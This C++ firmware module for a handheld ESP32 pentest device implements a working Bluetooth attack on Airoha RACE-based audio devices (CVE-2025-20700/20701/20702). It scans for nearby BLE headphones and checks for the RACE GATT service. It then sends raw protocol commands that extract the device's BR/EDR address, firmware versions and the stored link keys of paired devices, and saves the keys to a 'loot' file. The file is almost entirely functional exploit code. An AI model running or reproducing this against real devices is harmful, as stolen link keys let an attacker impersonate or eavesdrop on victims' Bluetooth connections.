// AWOKxDAG — Airoha RACE (CVE-2025-20700/20701/20702) GATT intel flow
// (compiled as part of the sketch; see awok_common.h)
//
// Hybrid port of HaleHound-CYD v3.5.5 `airoha_race.cpp` (MIT, Jesse C. Hale)
// reimplemented on NimBLE for the Dual C5:
//   1. scan for named BLE audio devices
//   2. probe the selected device for the Airoha (or Sony variant) RACE GATT
//      service and its write/notify characteristics
//   3. attack: RACE protocol commands SDK version (0x0301), BD_ADDR (0x0CD5),
//      build version (0x1E08) and link key extraction (0x0CC0)
//   4. report + optional loot file in /awokxdag/airoha_race_<mac>.txt
//
// BLE Central is required, so this is limited to the C5 screen boards that
// build the gatt-audit NimBLE profile (Central + Observer + Broadcaster).

#if defined(AWOK_GATT_AUDIT) && !defined(AWOK_HEADLESS)
#define AWOK_AIROHARACE_SUPPORTED 1
#else
#define AWOK_AIROHARACE_SUPPORTED 0
#endif

constexpr int kArcMaxDevices = 16;
constexpr uint32_t kArcScanMs = 6000;
constexpr int kArcReportPages = 2;
constexpr int kArcNotifBufSize = 200;
constexpr int kArcLinkKeyRecordSize = 22;

#define RACE_HEAD_STANDARD 0x05
#define RACE_TYPE_REQUEST 0x5A
#define RACE_TYPE_RESPONSE 0x5B
#define RACE_HEADER_SIZE 6

#define RACE_CMD_SDK_VERSION 0x0301
#define RACE_CMD_FLASH_READ 0x0403
#define RACE_CMD_GET_LINK_KEY 0x0CC0
#define RACE_CMD_GET_BD_ADDR 0x0CD5
#define RACE_CMD_BUILD_VERSION 0x1E08

enum ArcResult : uint8_t {
  kArcNone = 0,
  kArcUnreachable,
  kArcNoService,
  kArcVulnerable
};

struct ArcDevice {
  char addr[18] = {0};
  uint8_t addrType = 0;
  int8_t rssi = -127;
  char name[24] = {0};
  uint8_t result = kArcNone;
  bool isSonyVariant = false;
};

struct ArcIntelResult {
  char sdkVersion[32] = {0};
  bool hasSdkVersion = false;
  uint8_t brEdrAddr[6] = {0};
  bool hasBrEdr = false;
  char buildVersion[32] = {0};
  bool hasBuildVersion = false;
  uint8_t linkKeyData[128] = {0};
  size_t linkKeyLen = 0;
  bool hasLinkKeys = false;
  int linkKeyCount = 0;
};

#if AWOK_AIROHARACE_SUPPORTED

static ArcDevice arcDevices[kArcMaxDevices];
static int arcDeviceCount = 0;
static int arcSelected = -1;
static int arcPhase = 0;  // 0 = list, 1 = probe result, 2 = attacking, 3 = report
static int arcReportPage = 0;
static bool arcSdOk = false;
static char arcProbeMessage[48] = {0};
static char arcStatus[48] = {0};
static ArcIntelResult arcIntel;

static NimBLEClient* arcClient = nullptr;
static NimBLERemoteCharacteristic* arcTx = nullptr;
static NimBLERemoteCharacteristic* arcRx = nullptr;
static volatile bool arcNotifRx = false;
static uint8_t arcNotifData[kArcNotifBufSize];
static volatile size_t arcNotifLen = 0;

static const char kArcAirohaService[] = "5052494D-2DAB-0341-6972-6F6861424C45";
static const char kArcAirohaTx[] = "43484152-2DAB-3241-6972-6F6861424C45";
static const char kArcAirohaRx[] = "43484152-2DAB-3141-6972-6F6861424C45";
static const char kArcSonyService[] = "dc405470-a351-4a59-97d8-2e2e3b207fbb";
static const char kArcSonyTx[] = "bfd869fa-a3f2-4c2f-bcff-3eb1ec80cead";
static const char kArcSonyRx[] = "2a6b6575-faf6-418c-923f-ccd63a56d955";

static const char* arcResultStr(uint8_t r) {
  switch (r) {
    case kArcUnreachable: return "UNREACHABLE";
    case kArcNoService: return "NO RACE SERVICE";
    case kArcVulnerable: return "VULNERABLE";
    default: return "NOT TESTED";
  }
}

static uint16_t arcResultColor(uint8_t r) {
  switch (r) {
    case kArcNoService: return kMuted;
    case kArcVulnerable: return kBad;
    default: return kMuted;
  }
}

static void arcNotifyCb(NimBLERemoteCharacteristic*, uint8_t* data, size_t len,
                        bool) {
  arcNotifLen = len > sizeof(arcNotifData) ? sizeof(arcNotifData) : len;
  memcpy(arcNotifData, data, arcNotifLen);
  arcNotifRx = true;
}

static void arcReleaseClient() {
  arcTx = nullptr;
  arcRx = nullptr;
  if (!arcClient) return;
  if (arcClient->isConnected()) {
    arcClient->disconnect();
    const uint32_t started = millis();
    while (arcClient->isConnected() && millis() - started < 1500) delay(10);
    delay(20);
  }
  if (!arcClient->isConnected()) {
    if (NimBLEDevice::deleteClient(arcClient)) arcClient = nullptr;
  }
}

static bool arcConnectSelected() {
  if (arcSelected < 0 || arcSelected >= arcDeviceCount) return false;
  if (arcClient && arcClient->isConnected()) return true;
  arcReleaseClient();
  if (!arcClient) arcClient = NimBLEDevice::createClient();
  if (!arcClient) return false;
  arcClient->setConnectTimeout(5000);
  const ArcDevice& d = arcDevices[arcSelected];
  const NimBLEAddress address(d.addr, d.addrType);
  return arcClient->connect(address, true, false, false);
}

static NimBLERemoteService* arcFindService(bool* sonyOut) {
  if (!arcClient) return nullptr;
  NimBLERemoteService* svc = arcClient->getService(NimBLEUUID(kArcAirohaService));
  if (svc) {
    if (sonyOut) *sonyOut = false;
    return svc;
  }
  svc = arcClient->getService(NimBLEUUID(kArcSonyService));
  if (svc) {
    if (sonyOut) *sonyOut = true;
    return svc;
  }
  return nullptr;
}

static void arcFindChars(NimBLERemoteService* svc, bool sony, bool refresh,
                         NimBLERemoteCharacteristic** txOut,
                         NimBLERemoteCharacteristic** rxOut) {
  NimBLERemoteCharacteristic* tx =
      svc->getCharacteristic(sony ? kArcSonyTx : kArcAirohaTx);
  NimBLERemoteCharacteristic* rx =
      svc->getCharacteristic(sony ? kArcSonyRx : kArcAirohaRx);
  if (!tx || !rx) {
    const std::vector<NimBLERemoteCharacteristic*>& chars =
        svc->getCharacteristics(refresh);
    for (NimBLERemoteCharacteristic* c : chars) {
      if (!c) continue;
      if (!tx && (c->canWrite() || c->canWriteNoResponse())) tx = c;
      if (!rx && c->canNotify()) rx = c;
    }
  }
  *txOut = tx;
  *rxOut = rx;
}

static bool arcSendCmd(NimBLERemoteCharacteristic* tx, uint16_t cmdId,
                       const uint8_t* payload, size_t payloadLen) {
  if (!tx || payloadLen > 32) return false;
  uint8_t pkt[RACE_HEADER_SIZE + 32];
  const uint16_t length = static_cast<uint16_t>(payloadLen + 2);
  pkt[0] = RACE_HEAD_STANDARD;
  pkt[1] = RACE_TYPE_REQUEST;
  pkt[2] = static_cast<uint8_t>(length & 0xFF);
  pkt[3] = static_cast<uint8_t>(length >> 8);
  pkt[4] = static_cast<uint8_t>(cmdId & 0xFF);
  pkt[5] = static_cast<uint8_t>(cmdId >> 8);
  if (payloadLen > 0 && payload) memcpy(&pkt[6], payload, payloadLen);
  arcNotifRx = false;
  arcNotifLen = 0;
  if (!tx->writeValue(pkt, RACE_HEADER_SIZE + payloadLen, tx->canWrite()))
    return false;
  Serial.printf("[airoharace] sent cmd 0x%04X (%u B)\n",
                static_cast<unsigned>(cmdId),
                static_cast<unsigned>(RACE_HEADER_SIZE + payloadLen));
  return true;
}

static bool arcWaitResponse(uint32_t timeoutMs) {
  const uint32_t t0 = millis();
  while (millis() - t0 < timeoutMs && !arcNotifRx) delay(20);
  return arcNotifRx;
}

static uint8_t* arcParseResponse(uint16_t expectedCmdId, size_t* outPayloadLen) {
  if (arcNotifLen < RACE_HEADER_SIZE) return nullptr;
  if (arcNotifData[0] != RACE_HEAD_STANDARD) return nullptr;
  if (arcNotifData[1] != RACE_TYPE_RESPONSE) return nullptr;
  const uint16_t respCmd = static_cast<uint16_t>(arcNotifData[4]) |
                           (static_cast<uint16_t>(arcNotifData[5]) << 8);
  if (respCmd != expectedCmdId) return nullptr;
  const uint16_t length = static_cast<uint16_t>(arcNotifData[2]) |
                          (static_cast<uint16_t>(arcNotifData[3]) << 8);
  size_t payloadLen = (length >= 2) ? (length - 2) : 0;
  if (RACE_HEADER_SIZE + payloadLen > arcNotifLen)
    payloadLen = arcNotifLen - RACE_HEADER_SIZE;
  if (outPayloadLen) *outPayloadLen = payloadLen;
  return &arcNotifData[RACE_HEADER_SIZE];
}

static void arcScanDevices() {
  arcDeviceCount = 0;
  arcSelected = -1;
  arcReportPage = 0;
  arcSdOk = false;
  arcPhase = 0;
  arcProbeMessage[0] = 0;
  reconResultPage = 0;
  arcReleaseClient();
  if (!ensureBleReady(false)) {
    airohaRaceActive = false;
    return;
  }
  drawAirohaRace();
  NimBLEScan* scan = NimBLEDevice::getScan();
  configureBleScan(scan, nullptr, true, 100, 80, 0);
  NimBLEScanResults results = scan->getResults(kArcScanMs, false);
  const int total = results.getCount();
  for (int i = 0; i < total && arcDeviceCount < kArcMaxDevices; ++i) {
    const NimBLEAdvertisedDevice* device = results.getDevice(i);
    if (!device) continue;
    if (!device->haveName() || device->getName().length() == 0) continue;
    if (device->getRSSI() < -85) continue;
    const std::string addrStr = device->getAddress().toString();
    bool dup = false;
    for (int j = 0; j < arcDeviceCount; ++j) {
      if (strcmp(arcDevices[j].addr, addrStr.c_str()) == 0) {
        dup = true;
        break;
      }
    }
    if (dup) continue;
    ArcDevice& d = arcDevices[arcDeviceCount];
    strncpy(d.addr, addrStr.c_str(), sizeof(d.addr) - 1);
    d.addr[sizeof(d.addr) - 1] = 0;
    d.addrType = device->getAddressType();
    d.rssi = device->getRSSI();
    strncpy(d.name, device->getName().c_str(), sizeof(d.name) - 1);
    d.name[sizeof(d.name) - 1] = 0;
    d.result = kArcNone;
    d.isSonyVariant = false;
    Serial.printf("[airoharace] %s %s rssi=%d\n", d.name, d.addr,
                  static_cast<int>(d.rssi));
    arcDeviceCount++;
  }
  scan->clearResults();
  Serial.printf("$AIROHARACE,SCAN,%d\n", arcDeviceCount);
  arcPhase = 0;
  drawAirohaRace();
}

static void arcProbeDevice(int index) {
  if (index < 0 || index >= arcDeviceCount) return;
  arcReleaseClient();
  arcSelected = index;
  arcPhase = 1;
  arcSdOk = false;
  arcNotifRx = false;
  arcNotifLen = 0;
  ArcDevice& d = arcDevices[index];
  d.result = kArcUnreachable;
  snprintf(arcProbeMessage, sizeof(arcProbeMessage), "Connecting...");
  drawAirohaRace();

  if (!arcConnectSelected()) {
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "GATT connect failed");
    Serial.printf("$AIROHARACE,PROBE,%s,%s,UNREACHABLE\n", d.addr, d.name);
    drawAirohaRace();
    return;
  }
  snprintf(arcProbeMessage, sizeof(arcProbeMessage), "Finding RACE service...");
  drawAirohaRace();
  bool sony = false;
  NimBLERemoteService* svc = arcFindService(&sony);
  if (!svc) {
    d.result = kArcNoService;
    arcReleaseClient();
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "RACE service absent");
    Serial.printf("$AIROHARACE,PROBE,%s,%s,NO_SERVICE\n", d.addr, d.name);
    drawAirohaRace();
    return;
  }
  d.isSonyVariant = sony;
  snprintf(arcProbeMessage, sizeof(arcProbeMessage), "Checking TX/RX chars...");
  drawAirohaRace();
  NimBLERemoteCharacteristic* tx = nullptr;
  NimBLERemoteCharacteristic* rx = nullptr;
  arcFindChars(svc, sony, false, &tx, &rx);
  if (tx && rx) {
    d.result = kArcVulnerable;
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "TX/RX ready - VULNERABLE");
  } else {
    d.result = kArcNoService;
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "Chars missing - patched?");
  }
  Serial.printf("$AIROHARACE,PROBE,%s,%s,%s,%s\n", d.addr, d.name,
                arcResultStr(d.result), sony ? "sony" : "airoha");
  drawAirohaRace();
}

static void arcRunAttack() {
  if (arcSelected < 0 || arcSelected >= arcDeviceCount) return;
  ArcDevice& d = arcDevices[arcSelected];
  arcPhase = 2;
  memset(&arcIntel, 0, sizeof(arcIntel));
  snprintf(arcStatus, sizeof(arcStatus), "Reconnecting...");
  drawAirohaRace();

  if (!arcConnectSelected()) {
    arcPhase = 1;
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "Reconnect failed");
    drawAirohaRace();
    return;
  }
  bool sony = false;
  NimBLERemoteService* svc = arcFindService(&sony);
  if (!svc) {
    arcReleaseClient();
    arcPhase = 1;
    d.result = kArcNoService;
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "RACE service missing");
    drawAirohaRace();
    return;
  }
  d.isSonyVariant = sony;
  NimBLERemoteCharacteristic* tx = nullptr;
  NimBLERemoteCharacteristic* rx = nullptr;
  arcFindChars(svc, sony, false, &tx, &rx);
  if (!tx || !rx) {
    arcReleaseClient();
    arcPhase = 1;
    d.result = kArcNoService;
    snprintf(arcProbeMessage, sizeof(arcProbeMessage), "TX/RX chars missing");
    drawAirohaRace();
    return;
  }
  arcTx = tx;
  arcRx = rx;
  if (arcRx->canNotify()) {
    arcRx->subscribe(true, arcNotifyCb);
    delay(100);
  }
  arcClient->exchangeMTU();

  // Command 1: SDK version (0x0301).
  snprintf(arcStatus, sizeof(arcStatus), "SDK version...");
  drawAirohaRace();
  if (arcSendCmd(arcTx, RACE_CMD_SDK_VERSION, nullptr, 0) &&
      arcWaitResponse(3000)) {
    size_t pLen = 0;
    uint8_t* payload = arcParseResponse(RACE_CMD_SDK_VERSION, &pLen);
    if (payload && pLen > 0) {
      const size_t strStart = pLen > 1 ? 1 : 0;
      size_t copyLen = pLen - strStart;
      if (copyLen > sizeof(arcIntel.sdkVersion) - 1)
        copyLen = sizeof(arcIntel.sdkVersion) - 1;
      memcpy(arcIntel.sdkVersion, &payload[strStart], copyLen);
      arcIntel.sdkVersion[copyLen] = 0;
      arcIntel.hasSdkVersion = true;
      Serial.printf("[airoharace] SDK: %.28s\n", arcIntel.sdkVersion);
    }
  }

  // Command 2: BD_ADDR (0x0CD5).
  snprintf(arcStatus, sizeof(arcStatus), "BD_ADDR...");
  drawAirohaRace();
  if (arcSendCmd(arcTx, RACE_CMD_GET_BD_ADDR, nullptr, 0) &&
      arcWaitResponse(3000)) {
    size_t pLen = 0;
    uint8_t* payload = arcParseResponse(RACE_CMD_GET_BD_ADDR, &pLen);
    if (payload && pLen >= 8) {
      for (int i = 0; i < 6; ++i) arcIntel.brEdrAddr[i] = payload[2 + (5 - i)];
      arcIntel.hasBrEdr = true;
      Serial.printf("[airoharace] BR/EDR: %02X:%02X:%02X:%02X:%02X:%02X\n",
                    arcIntel.brEdrAddr[0], arcIntel.brEdrAddr[1],
                    arcIntel.brEdrAddr[2], arcIntel.brEdrAddr[3],
                    arcIntel.brEdrAddr[4], arcIntel.brEdrAddr[5]);
    }
  }

  // Command 3: Build version (0x1E08).
  snprintf(arcStatus, sizeof(arcStatus), "Build version...");
  drawAirohaRace();
  if (arcSendCmd(arcTx, RACE_CMD_BUILD_VERSION, nullptr, 0) &&
      arcWaitResponse(3000)) {
    size_t pLen = 0;
    uint8_t* payload = arcParseResponse(RACE_CMD_BUILD_VERSION, &pLen);
    if (payload && pLen > 0) {
      const size_t strStart = pLen > 1 ? 1 : 0;
      size_t copyLen = pLen - strStart;
      if (copyLen > sizeof(arcIntel.buildVersion) - 1)
        copyLen = sizeof(arcIntel.buildVersion) - 1;
      memcpy(arcIntel.buildVersion, &payload[strStart], copyLen);
      arcIntel.buildVersion[copyLen] = 0;
      arcIntel.hasBuildVersion = true;
      Serial.printf("[airoharace] Build: %.28s\n", arcIntel.buildVersion);
    }
  }

  // Command 4: Link keys (0x0CC0).
  snprintf(arcStatus, sizeof(arcStatus), "Link keys...");
  drawAirohaRace();
  if (arcSendCmd(arcTx, RACE_CMD_GET_LINK_KEY, nullptr, 0) &&
      arcWaitResponse(5000)) {
    size_t pLen = 0;
    uint8_t* payload = arcParseResponse(RACE_CMD_GET_LINK_KEY, &pLen);
    if (payload && pLen >= 3) {
      const int numDevices = payload[1];
      arcIntel.linkKeyCount = numDevices;
      size_t dataLen = pLen - 3;
      if (dataLen > sizeof(arcIntel.linkKeyData))
        dataLen = sizeof(arcIntel.linkKeyData);
      memcpy(arcIntel.linkKeyData, &payload[3], dataLen);
      arcIntel.linkKeyLen = dataLen;
      arcIntel.hasLinkKeys = numDevices > 0;
      Serial.printf("[airoharace] %d link key(s) extracted\n", numDevices);
    }
  }

  arcReleaseClient();
  arcPhase = 3;
  arcReportPage = 0;
  Serial.printf("$AIROHARACE,RESULT,%s,%s,%s,%s,%s,%d\n", d.addr, d.name,
                arcResultStr(d.result), sony ? "sony" : "airoha",
                arcIntel.hasBrEdr ? "br_edr" : "no_br_edr",
                arcIntel.linkKeyCount);
  recordFirmwareAudit("active_test", "airoha_race_attack",
                      (arcIntel.hasSdkVersion || arcIntel.hasBrEdr ||
                       arcIntel.hasLinkKeys)
                          ? "success"
                          : "no_response",
                      "address=" + String(d.addr) +
                          "; link_keys=" + String(arcIntel.linkKeyCount) +
                          "; variant=" + (sony ? "sony" : "airoha"));
  drawAirohaRace();
}

static bool arcSaveLoot() {
  if (arcSelected < 0 || arcSelected >= arcDeviceCount) return false;
  if (!ensureSdCard()) return false;
  const ArcDevice& d = arcDevices[arcSelected];
  char safe[18];
  snprintf(safe, sizeof(safe), "%s", d.addr);
  for (int i = 0; i < 17; ++i)
    if (safe[i] == ':') safe[i] = '-';
  char path[64];
  snprintf(path, sizeof(path), "/awokxdag/airoha_race_%s.txt", safe);
  File file = SD.open(path, FILE_WRITE);
  if (!file) {
    sdReady = false;
    return false;
  }
  file.println("========================================");
  file.println("  AIROHA RACE INTEL REPORT");
  file.println("  CVE-2025-20700/20701/20702");
  file.println("  Logic ported from HaleHound-CYD v3.5.5 (MIT)");
  file.println("========================================");
  file.println();
  file.printf("Target: %s\n", d.name);
  file.printf("BLE MAC: %s\n", d.addr);
  file.printf("RSSI:    %d dBm\n", static_cast<int>(d.rssi));
  file.printf("Type:    %s\n", d.isSonyVariant ? "Sony RACE" : "Airoha RACE");
  file.println();
  if (arcIntel.hasBrEdr) {
    file.printf("BR/EDR Address: %02X:%02X:%02X:%02X:%02X:%02X\n",
                arcIntel.brEdrAddr[0], arcIntel.brEdrAddr[1],
                arcIntel.brEdrAddr[2], arcIntel.brEdrAddr[3],
                arcIntel.brEdrAddr[4], arcIntel.brEdrAddr[5]);
  } else {
    file.println("BR/EDR Address: Not extracted");
  }
  file.println();
  file.printf("SDK Version: %s\n",
              arcIntel.hasSdkVersion ? arcIntel.sdkVersion : "Unknown");
  file.printf("Build Version: %s\n",
              arcIntel.hasBuildVersion ? arcIntel.buildVersion : "Unknown");
  file.println();
  file.println("-- Link Keys --");
  if (arcIntel.hasLinkKeys && arcIntel.linkKeyLen > 0) {
    file.printf("  Devices: %d\n", arcIntel.linkKeyCount);
    for (int k = 0;
         k < arcIntel.linkKeyCount &&
         static_cast<size_t>((k + 1) * kArcLinkKeyRecordSize) <=
             arcIntel.linkKeyLen;
         ++k) {
      const uint8_t* rec = &arcIntel.linkKeyData[k * kArcLinkKeyRecordSize];
      file.printf("  Device %d BD_ADDR: %02X:%02X:%02X:%02X:%02X:%02X\n", k + 1,
                  rec[0], rec[1], rec[2], rec[3], rec[4], rec[5]);
      file.print("  Link Key: ");
      for (int b = 6; b < kArcLinkKeyRecordSize; ++b)
        file.printf("%02X ", rec[b]);
      file.println();
    }
  } else {
    file.println("  No link keys extracted");
  }
  file.println();
  file.println("========================================");
  file.close();
  Serial.printf("[airoharace] loot saved to %s\n", path);
  return true;
}

static void arcDrawLine(int y, uint16_t color, const String& text) {
  display.setTextSize(1);
  display.setTextColor(color, kBackground);
  display.setCursor(scaleX(6), scaleY(y));
  display.print(clipped(text, 38));
}

static void arcHexString(const uint8_t* data, size_t len, char* out,
                         size_t outSize) {
  size_t pos = 0;
  if (outSize == 0) return;
  out[0] = 0;
  for (size_t i = 0; i < len && pos + 3 < outSize; ++i)
    pos += snprintf(out + pos, outSize - pos, "%02X", data[i]);
}
#endif  // AWOK_AIROHARACE_SUPPORTED

void drawAirohaRace() {
  currentView = View::kAirohaRace;
  display.fillScreen(kBackground);
#if !AWOK_AIROHARACE_SUPPORTED
  drawHeader("AIROHA RACE", "not available on this build");
  display.setTextSize(1);
  display.setTextColor(kWarn, kBackground);
  display.setCursor(scaleX(8), scaleY(64));
  display.print("Airoha RACE needs BLE Central.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(8), scaleY(84));
  display.print("Only the C5 screen (gatt-audit)");
  display.setCursor(scaleX(8), scaleY(98));
  display.print("profile builds the GATT client.");
  drawConfirmBanner();
  drawFooter("Back", "Home");
  return;
#else
  if (arcPhase == 0) {
    drawHeader("AIROHA RACE",
               String(arcDeviceCount) + " device(s)" +
                   reconResultPageLabel(arcDeviceCount));
    const int startIdx = reconResultPage * kMenuPerPage;
    for (int row = 0; row < kMenuPerPage; ++row) {
      const int idx = startIdx + row;
      if (idx >= arcDeviceCount) break;
      char det[48];
      snprintf(det, sizeof(det), "%s  %d dBm  %s", arcDevices[idx].addr,
               static_cast<int>(arcDevices[idx].rssi),
               arcResultStr(arcDevices[idx].result));
      const uint16_t outline = idx == arcSelected
                                   ? kGood
                                   : arcResultColor(arcDevices[idx].result);
      drawMenuCard(kMenuFirstY + row * kMenuRowPitch, arcDevices[idx].name, det,
                   outline);
    }
    if (arcDeviceCount == 0) {
      display.setTextColor(kMuted, kBackground);
      display.setCursor(scaleX(10), scaleY(74));
      display.print("No named BLE devices found yet.");
      display.setCursor(scaleX(10), scaleY(90));
      display.print("Tap Rescan to scan 6 s again.");
    }
    drawReconResultFooter("Back", "Rescan", arcDeviceCount);
    drawConfirmBanner();
  } else if (arcPhase == 1) {
    const ArcDevice& d = arcDevices[arcSelected];
    drawHeader("AIROHA RACE", String(d.name) + " | " + arcResultStr(d.result));
    display.setTextSize(2);
    display.setTextColor(arcResultColor(d.result), kBackground);
    display.setCursor(scaleX(8), scaleY(54));
    display.print(arcResultStr(d.result));
    arcDrawLine(94, kForeground, String("Target: ") + d.name);
    arcDrawLine(108, kForeground, String("BLE: ") + d.addr);
    arcDrawLine(122, kMuted, String("RSSI: ") + String(d.rssi) + " dBm");
    arcDrawLine(136, kMuted, String("Variant: ") + (d.isSonyVariant ? "Sony" : "Airoha"));
    arcDrawLine(154, kWarn, String(arcProbeMessage));
    const bool canAttack = d.result == kArcVulnerable;
    display.setTextColor(kMuted, kBackground);
    display.setCursor(scaleX(8), scaleY(184));
    display.print(canAttack ? "Tap Attack to run RACE intel commands."
                            : "Attack unavailable for this probe result.");
    drawConfirmBanner();
    drawFooter("List", canAttack ? "Attack" : "Home");
  } else if (arcPhase == 2) {
    drawHeader("AIROHA RACE", "attacking...");
    display.setTextSize(2);
    display.setTextColor(kBad, kBackground);
    display.setCursor(scaleX(8), scaleY(56));
    display.print("ATTACKING");
    arcDrawLine(98, kForeground, String("Target: ") + arcDevices[arcSelected].name);
    arcDrawLine(112, kForeground, arcDevices[arcSelected].addr);
    arcDrawLine(136, kWarn, String(arcStatus));
    arcDrawLine(160, kMuted, "Do not power off during attack.");
    drawFooter("Wait", "Wait");
  } else {
    const ArcDevice& d = arcDevices[arcSelected];
    drawHeader("RACE INTEL REPORT",
               "page " + String(arcReportPage + 1) + "/" + String(kArcReportPages));
    if (arcReportPage == 0) {
      arcDrawLine(52, kForeground, String("Target: ") + d.name);
      arcDrawLine(66, kForeground, String("BLE: ") + d.addr);
      arcDrawLine(80, kAccent, String("Type: ") +
                                   (d.isSonyVariant ? "Sony RACE" : "Airoha RACE"));
      if (arcIntel.hasBrEdr) {
        char br[40];
        snprintf(br, sizeof(br), "%02X:%02X:%02X:%02X:%02X:%02X",
                 arcIntel.brEdrAddr[0], arcIntel.brEdrAddr[1],
                 arcIntel.brEdrAddr[2], arcIntel.brEdrAddr[3],
                 arcIntel.brEdrAddr[4], arcIntel.brEdrAddr[5]);
        arcDrawLine(94, kBad, String("BR/EDR: ") + br);
      } else {
        arcDrawLine(94, kMuted, "BR/EDR: not extracted");
      }
      arcDrawLine(108, arcIntel.hasSdkVersion ? kForeground : kMuted,
                  String("SDK: ") +
                      (arcIntel.hasSdkVersion ? arcIntel.sdkVersion : "unknown"));
      arcDrawLine(122, arcIntel.hasBuildVersion ? kForeground : kMuted,
                  String("Build: ") +
                      (arcIntel.hasBuildVersion ? arcIntel.buildVersion
                                                : "unknown"));
      arcDrawLine(136, arcIntel.hasLinkKeys ? kGood : kMuted,
                  arcIntel.hasLinkKeys
                      ? "Link keys: " + String(arcIntel.linkKeyCount) +
                            " extracted"
                      : "Link keys: none extracted");
      arcDrawLine(158, kMuted, "Page 2 shows link key material.");
    } else {
      arcDrawLine(52, kAccent, String("Link keys: ") +
                                   String(arcIntel.linkKeyCount) + " device(s)");
      int line = 68;
      int shown = 0;
      for (int k = 0;
           k < arcIntel.linkKeyCount && line + 26 < 260 &&
           static_cast<size_t>((k + 1) * kArcLinkKeyRecordSize) <=
               arcIntel.linkKeyLen;
           ++k, ++shown) {
        const uint8_t* rec = &arcIntel.linkKeyData[k * kArcLinkKeyRecordSize];
        char bd[40];
        snprintf(bd, sizeof(bd), "Dev%d BD: %02X:%02X:%02X:%02X:%02X:%02X",
                 k + 1, rec[0], rec[1], rec[2], rec[3], rec[4], rec[5]);
        arcDrawLine(line, kForeground, bd);
        line += 14;
        char keyHex[40];
        arcHexString(rec + 6, 16, keyHex, sizeof(keyHex));
        arcDrawLine(line, kMuted, String(keyHex));
        line += 16;
      }
      if (!shown)
        arcDrawLine(68, kMuted, "No link keys extracted.");
      if (arcIntel.linkKeyCount > shown)
        arcDrawLine(line, kMuted,
                    String("+") + String(arcIntel.linkKeyCount - shown) +
                        " more in saved loot");
    }
    drawFourButtonFooter("Attacks", "Prev", "Next", arcSdOk ? "Saved" : "Save");
  }
#endif
}

void startAirohaRace() {
  if (!confirmActiveTest("Airoha RACE")) {
    airohaRaceActive = false;
#if AWOK_AIROHARACE_SUPPORTED
    arcPhase = 0;
#endif
    drawAirohaRace();
    return;
  }
#if !AWOK_AIROHARACE_SUPPORTED
  airohaRaceActive = false;
  drawAirohaRace();
  return;
#else
  if (!stopActiveTools()) return;
  airohaRaceActive = true;
  signalMonitorActive = false;
  arcReleaseClient();
  arcPhase = 0;
  arcDeviceCount = 0;
  arcSelected = -1;
  arcReportPage = 0;
  arcSdOk = false;
  recordFirmwareAudit("active_test", "airoha_race_scan", "success",
                      "RACE scan started");
  Serial.println("[airoharace] scan started");
  arcScanDevices();
  if (airohaRaceActive) drawAirohaRace();
#endif
}

void stopAirohaRace() {
  if (!airohaRaceActive) return;
  airohaRaceActive = false;
#if AWOK_AIROHARACE_SUPPORTED
  arcReleaseClient();
  if (arcClient == nullptr) releaseBleMemory();
  recordFirmwareAudit("active_test", "airoha_race_scan", "stopped",
                      "devices=" + String(arcDeviceCount));
#endif
  Serial.println("[airoharace] stopped");
}

void updateAirohaRace() {
  // Probe and attack runs are blocking; no background work is needed here.
}

void handleAirohaRaceTouch(int x, int y) {
#if !AWOK_AIROHARACE_SUPPORTED
  if (x < kDesignWidth / 2) drawAttacksMenu();
  else drawHome();
  return;
#else
  if (arcPhase == 0) {
    if (y >= kMenuFirstY && y < kFooterTopDesign) {
      const int row = (y - kMenuFirstY) / kMenuRowPitch;
      const int within = (y - kMenuFirstY) - row * kMenuRowPitch;
      const int idx = reconResultPage * kMenuPerPage + row;
      if (row < kMenuPerPage && within < kMenuCardHeight && idx < arcDeviceCount)
        arcProbeDevice(idx);
      return;
    }
    if (y < kFooterTopDesign) return;
    const int a = reconResultFooterHit(x, arcDeviceCount, true);
    if (a == 0) {
      stopAirohaRace();
      drawAttacksMenu();
    } else if (a == 3) {
      arcScanDevices();
    } else {
      drawAirohaRace();
    }
    return;
  }
  if (arcPhase == 1) {
    if (y < kFooterTopDesign) return;
    if (x < kDesignWidth / 2) {
      arcPhase = 0;
      drawAirohaRace();
    } else {
      const ArcDevice& d = arcDevices[arcSelected];
      if (d.result == kArcVulnerable) {
        arcRunAttack();
      } else {
        stopAirohaRace();
        drawAttacksMenu();
      }
    }
    return;
  }
  if (arcPhase == 2) return;
  if (y < kFooterTopDesign) return;
  if (x < 60) {
    stopAirohaRace();
    drawAttacksMenu();
  } else if (x < 120) {
    arcReportPage = (arcReportPage + kArcReportPages - 1) % kArcReportPages;
    drawAirohaRace();
  } else if (x < 180) {
    arcReportPage = (arcReportPage + 1) % kArcReportPages;
    drawAirohaRace();
  } else {
    arcSdOk = arcSaveLoot();
    drawAirohaRace();
  }
#endif
}
